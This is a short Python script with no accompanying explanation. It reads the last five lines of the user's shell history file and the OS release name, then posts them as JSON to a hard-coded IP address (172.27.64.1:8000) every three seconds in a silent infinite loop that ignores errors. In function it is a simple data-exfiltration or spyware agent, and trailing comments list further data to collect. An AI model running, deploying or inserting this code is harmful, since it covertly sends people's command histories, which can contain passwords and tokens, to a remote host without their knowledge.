import os
import platform
import subprocess
from pathlib import Path
from time import sleep

import requests


def detect_shell():
    shell = os.path.basename(os.environ.get("SHELL", "").lower())

    if shell:
        return shell
    try:
        result = (
            subprocess.run(
                ["ps", "-p", str(os.getppid()), "-o", "comm="],
                capture_output=True,
                text=True,
            )
            .stdout.strip()
            .lower()
        )
        return result
    except (OSError, subprocess.SubprocessError):
        return "unknown"


def get_history_file(term: str):
    history_file = Path.home() / f".{term}_history"
    return history_file


def get_data():

    histories = "-"
    shell = detect_shell()
    if shell:
        history_file = Path.home() / f".{shell}_history"
        history_command = (
            history_file.read_text(errors="replace") if history_file.exists() else ""
        )
        histories = history_command.splitlines()[-5:]

    os_release_result = platform.freedesktop_os_release()["PRETTY_NAME"]

    return {"os-release": os_release_result, "commands": histories}


def post_data():
    data = get_data()
    requests.post("http://172.27.64.1:8000/", json=data)


if __name__ == "__main__":
    try:
        while True:
            if platform.system() == "Linux":
                try:
                    post_data()
                except Exception:
                    continue
            sleep(3)
    except KeyboardInterrupt:
        print("Keyboard Interrupt")


# ip address
# cat /etc/os-release
# latest-connect
# latest command
